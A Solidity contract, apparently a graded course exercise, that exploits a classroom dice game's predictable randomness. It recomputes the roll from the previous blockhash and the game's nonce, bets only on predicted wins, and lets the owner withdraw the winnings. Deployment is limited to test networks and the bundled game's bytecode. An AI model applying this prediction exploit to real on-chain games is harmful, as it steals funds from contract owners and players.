pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        require(block.chainid == 31337 || block.chainid == 1337 || block.chainid == 11155111, "Test networks only");
        require(diceGameAddress.codehash == keccak256(type(DiceGame).runtimeCode), "Expected classroom DiceGame");
        diceGame = DiceGame(diceGameAddress);
    }

    // Test network exercise for the bundled classroom DiceGame only.
    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    receive() external payable {}

    function riggedRoll() external {
        uint256 stake = 0.002 ether;
        if (address(this).balance < stake) revert NotEnoughETH(stake, address(this).balance);
        bytes memory inputs = abi.encodePacked(blockhash(block.number - 1), address(diceGame), diceGame.nonce());
        uint256 face = uint256(keccak256(inputs)) % 16;
        if (face >= 6) revert NotWinningRoll(face);
        diceGame.rollTheDice{ value: stake }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 funds = address(this).balance;
        if (funds < _amount) revert InsufficientBalance(_amount, funds);
        (bool paid, ) = payable(_addr).call{ value: _amount }("");
        require(paid, "Withdraw failed");
    }
}
